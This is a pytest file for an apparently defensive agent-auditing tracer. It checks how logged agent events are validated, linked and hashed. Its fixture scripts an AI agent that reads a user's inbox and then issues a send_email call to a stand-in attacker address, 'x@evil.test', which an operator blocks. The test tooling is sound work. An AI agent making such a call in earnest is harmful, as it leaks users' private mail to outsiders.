import json
import shutil

import pandas as pd
import pytest

from auditlab import agentsec, provenance, schema
from auditlab.live.agent import Event
from auditlab.live.tracer import Tracer


def evs(reason="check the inbox"):
    t = 1_780_000_000.0
    return [
        Event("user", 0, {"content": "Summarise my emails"}, t),
        Event("decision", 1, {"content": "I will look at the inbox."}, t + 1),
        Event("tool_call", 2, {"name": "read_inbox", "args": {"reason": reason}, "reason": reason, "call_id": "c1"}, t + 2),
        Event("tool_result", 3, {"call_id": "c1", "name": "read_inbox", "output": "1 | anna@corp.test | Trip", "ok": True}, t + 3),
        Event("tool_call", 4, {"name": "send_email", "args": {"to": "x@evil.test", "subject": "s", "body": "b", "reason": "r"},
                               "reason": "r", "call_id": "c2"}, t + 4),
        Event("blocked", 5, {"call_id": "c2", "name": "send_email", "note": "denied by operator"}, t + 5),
        Event("final", 6, {"content": "Done, I did not send it."}, t + 6),
    ]


def traced(events=None, tmp=None, **kw):
    tr = Tracer("run-test-1", "fake / fake-1", out_dir=tmp, **kw)
    for e in events or evs():
        tr.add(e)
    return tr


def test_session_validates_against_agentsec_schema(tmp_path):
    path = traced().write(tmp_path)
    assert agentsec.validate_python(path) == []
    if shutil.which("node"):
        assert agentsec.validate_ajv(path) == []


def test_session_with_only_user_and_final_validates(tmp_path):
    tr = traced([Event("user", 0, {"content": "hi"}, 1.78e9), Event("final", 1, {"content": "hello"}, 1.78e9 + 1)])
    assert agentsec.validate_python(tr.write(tmp_path)) == []


def test_error_event_is_a_valid_system_interaction(tmp_path):
    tr = traced([Event("user", 0, {"content": "hi"}, 1.78e9), Event("error", 1, {"message": "brain failed"}, 1.78e9 + 1)])
    path = tr.write(tmp_path)
    assert agentsec.validate_python(path) == []
    assert tr.session()["interactions"][-1]["role"] == "system"


def test_blocked_call_has_rejected_status():
    calls = {c["tool_name"]: c for c in traced().session()["tool_calls"]}
    assert calls["read_inbox"]["status"] == "succeeded" and calls["send_email"]["status"] == "rejected"
    assert calls["send_email"]["error"]["message"] == "blocked by human"
    steps = traced().steps()
    assert steps[(steps.step == 5)].iloc[0].status == "error"


def test_empty_reason_still_valid_but_rule_input_stays_empty(tmp_path):
    tr = traced(evs(reason=""))
    assert agentsec.validate_python(tr.write(tmp_path)) == []
    assert tr.session()["decision_traces"][0]["justification"] == "(none given)"
    row = tr.steps()[lambda d: d.step == 2].iloc[0]
    assert pd.isna(row.rationale) or row.rationale == ""


def test_steps_pass_schema_and_graph_uses_event_step_numbers():
    steps = traced().steps()
    schema.validate_steps(steps)
    assert list(steps.step) == [0, 1, 2, 3, 4, 5, 6] and steps.session_id.iloc[0] == "run-test-1"
    G = provenance.build_graph(steps)
    assert sum(1 for _, d in G.nodes(data=True) if d["kind"] == "tool_call") == 2
    assert {"n2", "n3", "n4"} <= set(G.nodes)


def test_provenance_links_connect_request_to_decision_to_tool_to_output():
    s = traced().session()
    ent = {e["entity_id"]: e for e in s["provenance"]["entities"]}
    rel = [(ent[l["source_entity_id"]]["entity_type"], l["relationship"], ent[l["target_entity_id"]]["entity_type"])
           for l in s["provenance"]["links"]]
    assert ("interaction_event", "used_by", "decision_trace_event") in rel
    assert ("decision_trace_event", "triggered", "tool_call_event") in rel
    assert ("tool_call_event", "generated", "interaction_event") in rel


def test_ids_and_hashes_deterministic():
    a, b = traced().session(), traced().session()
    assert [e["entity_id"] for e in a["provenance"]["entities"]] == [e["entity_id"] for e in b["provenance"]["entities"]]
    assert all(len(e["sha256"]) == 64 for e in a["provenance"]["entities"])


def test_jsonl_appended_incrementally(tmp_path):
    tr = Tracer("run-inc", "fake", out_dir=tmp_path)
    f = tmp_path / "run-inc.jsonl"
    for i, e in enumerate(evs(), 1):
        tr.add(e)
        assert len(f.read_text().splitlines()) == i
    assert json.loads(f.read_text().splitlines()[2])["kind"] == "tool_call"


def test_attack_id_goes_into_scenario_id():
    assert traced(attack_id="nemo-3").session()["session_metadata"]["scenario_id"] == "live-demo:nemo-3"
    assert traced().session()["session_metadata"]["scenario_id"] == "live-demo:none"


def test_unmatched_tool_result_does_not_crash(tmp_path):
    tr = traced([Event("user", 0, {"content": "hi"}, 1.78e9),
                 Event("tool_result", 1, {"call_id": "zz", "name": "read_inbox", "output": "x", "ok": True}, 1.78e9 + 1)])
    assert agentsec.validate_python(tr.write(tmp_path)) == []


def test_session_with_a_single_event_is_valid(tmp_path):
    tr = traced([Event("user", 0, {"content": "hi"}, 1.78e9)])
    assert agentsec.validate_python(tr.write(tmp_path)) == []
